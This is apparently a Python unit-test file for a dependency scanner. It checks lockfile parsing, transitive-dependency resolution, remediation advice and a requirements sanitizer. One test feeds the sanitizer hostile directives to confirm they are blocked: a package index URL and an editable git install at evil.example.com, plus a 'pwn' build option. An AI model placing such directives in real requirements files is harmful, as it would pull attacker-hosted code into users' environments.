import json
import unittest
from unittest.mock import patch

from backend.core.lockfile_parser import (
    detect_file_type,
    parse_and_resolve_dependencies,
    _sanitize_requirements_lines,
)
from backend.core.remediation_advisor import generate_remediation_plan


class TestPhase1Lockfiles(unittest.TestCase):
    def test_poetry_lock_transitive_path(self):
        content = '''
[[package]]
name = "requests"
version = "2.31.0"

[package.dependencies]
urllib3 = ">=1.21.1"

[[package]]
name = "urllib3"
version = "1.26.18"
'''
        res = parse_and_resolve_dependencies("poetry.lock", content)
        self.assertEqual(res["file_type"], "poetry.lock")
        by_name = {d["name"]: d for d in res["dependencies"]}
        self.assertTrue(by_name["requests"]["is_direct"])
        self.assertFalse(by_name["urllib3"]["is_direct"])
        self.assertEqual(by_name["urllib3"]["introduced_by"], ["requests", "urllib3"])

    def test_uv_lock_parsing(self):
        content = '''
[[package]]
name = "fastapi"
version = "0.109.0"
dependencies = [{ name = "starlette" }]

[[package]]
name = "starlette"
version = "0.36.3"
'''
        res = parse_and_resolve_dependencies("uv.lock", content)
        self.assertEqual(res["file_type"], "uv.lock")
        by_name = {d["name"]: d for d in res["dependencies"]}
        self.assertTrue(by_name["fastapi"]["is_direct"])
        self.assertFalse(by_name["starlette"]["is_direct"])

    def test_pipfile_lock_parsing(self):
        content = json.dumps({
            "default": {"requests": {"version": "==2.28.1"}},
            "develop": {"pytest": {"version": "==8.0.0"}},
        })
        res = parse_and_resolve_dependencies("Pipfile.lock", content)
        self.assertEqual(res["file_type"], "pipfile.lock")
        self.assertEqual(res["total_dependencies"], 2)

    def test_pip_compile_parsing(self):
        content = (
            "requests==2.31.0\n"
            "urllib3==1.26.18\n"
            "    # via requests\n"
        )
        res = parse_and_resolve_dependencies("requirements.txt", content)
        self.assertEqual(res["file_type"], "pip-compile")
        by_name = {d["name"]: d for d in res["dependencies"]}
        self.assertTrue(by_name["requests"]["is_direct"])
        self.assertFalse(by_name["urllib3"]["is_direct"])

    def test_resolver_failure_falls_back_to_direct(self):
        with patch("backend.core.lockfile_parser._resolve_with_pip_dry_run", return_value=None):
            res = parse_and_resolve_dependencies("requirements.txt", "requests==2.28.1\n")
        self.assertEqual(res["resolution_status"], "direct_only")
        self.assertIn("direct dependencies only", res["resolution_notice"])
        self.assertEqual(len(res["dependencies"]), 1)

    def test_malicious_directives_blocked_never_executed(self):
        malicious = (
            "--index-url https://evil.example.com/simple\n"
            "-e git+https://evil.example.com/pkg.git#egg=evil\n"
            "--config-settings=--build-option=pwn\n"
            "requests==2.31.0\n"
        )
        safe, blocked = _sanitize_requirements_lines(malicious)
        self.assertEqual(safe, ["requests==2.31.0"])
        self.assertEqual(len(blocked), 3)

    def test_transitive_remediation_suggests_parent_upgrade(self):
        report = {
            "summary": {"total_vulnerabilities": 1, "vulnerable_packages": 1, "overall_risk": "HIGH"},
            "findings": [{
                "name": "urllib3",
                "version": "1.26.5",
                "is_direct": False,
                "introduced_by": ["requests", "urllib3"],
                "vulnerable": True,
                "vulnerability_count": 1,
                "vulnerabilities": [{"id": "CVE-2023-45803", "cve": "CVE-2023-45803", "severity": "MEDIUM", "fixed_version": "1.26.18"}],
            }],
        }
        plan = generate_remediation_plan(report)
        self.assertIn("requests", plan["recommendations"][0]["upgrade_command"])

    def test_unsupported_file_raises(self):
        with self.assertRaises(ValueError):
            detect_file_type("package.json", "{}")


if __name__ == "__main__":
    unittest.main()